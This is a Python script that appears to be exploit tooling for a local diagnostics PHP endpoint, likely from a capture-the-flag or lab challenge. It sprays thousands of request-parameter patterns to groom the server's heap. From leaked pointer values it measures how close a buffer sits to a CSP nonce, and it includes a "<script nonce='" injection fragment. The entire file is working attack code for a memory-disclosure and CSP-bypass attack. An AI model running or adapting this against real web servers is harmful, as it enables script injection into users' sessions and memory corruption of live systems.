#!/usr/bin/env python3
import urllib.request, urllib.parse, sys, itertools, time, re
BASE='http://127.0.0.1:18080/diag2.php'
def fetch(params):
    url=BASE+'?'+urllib.parse.urlencode(params, doseq=True)
    try:
        with urllib.request.urlopen(url, timeout=2) as r: txt=r.read().decode('latin1')
    except Exception as e:
        return None
    vals={}
    for line in txt.splitlines():
        p=line.split()
        if len(p)==3:
            vals[p[0]]=int(p[2],16)
    return vals

def make_extras(kind,n,sz,pad=0):
    if kind=='none': return []
    if kind=='same': return [(f'g{i}', 'G'*sz) for i in range(n)]
    if kind=='tail': return [('g','Q'*pad+"<script nonce='")]
    if kind=='stair': return [(f'g{i}', chr(65+i%26)*(sz+i%7)) for i in range(n)]
    return []
# warmups
for _ in range(20): fetch([('A','320'),('M','320'),('carry','C'*54)])
As=[104,112,120,128,144,160,192,224,248,256,264,280,300,312,320,336,352,384,416,448,480,512,520]
Ms=[0,1,8,16,24,32,40,48,56,64,72,80,88,96,104,112,120,128,144,160,192,224,248,255,256,264,280,300,312,320,336,352,384,416,448,480,512,800,1200]
patterns=[('none',0,0,0)]
for n in [1,2,3,4,6,8,12,16,24,32,40,48,64,80,96,112,128,160,192]:
  for sz in [1,2,4,8,16,24,31,32,33,39,40,41,48,56,64,72,80,88,96,104,112,120,128,144,160,192,224,248,255,256,264,280,300,320,352,384,448,512,640,768,1024]:
    patterns.append(('same',n,sz,0))
# one tail param around prior 25-byte barrier lengths
for pad in range(0,256): patterns.append(('tail',1,0,pad))
# staircases for allocator page perturbation
for n in [8,16,32,64,96,128]:
  for sz in [16,32,48,64,80,96,112,128,160,192,224,256,320]: patterns.append(('stair',n,sz,0))
print('patterns',len(patterns)); sys.stdout.flush()
best=[]; count=0
for A in As:
  for M in Ms:
    for kind,n,sz,pad in patterns:
      vals=fetch([('A',str(A)),('M',str(M)),('carry','C'*54)]+make_extras(kind,n,sz,pad))
      count+=1
      if not vals or 'fn' not in vals: continue
      dist=vals['nonce']-vals['fn']
      rec=(dist,A,M,kind,n,sz,pad,vals['fn'],vals['fm'],vals['fr'],vals['nonce'])
      if 0<dist<5000:
        best.append(rec)
        print('FNPOS',rec[:7], 'fn',hex(rec[7]), 'nonce',hex(rec[10])); sys.stdout.flush()
        if dist <= 6*A+16:
          print('REACHABLE',rec); raise SystemExit
      if count%10000==0:
        sb=sorted([x for x in best if x[0]>0])[:5]
        print('progress',count,'best',[(x[0],x[1],x[2],x[3],x[4],x[5],x[6]) for x in sb]); sys.stdout.flush()
print('done',count,'best count',len(best))
for r in sorted(best)[:50]: print(r)
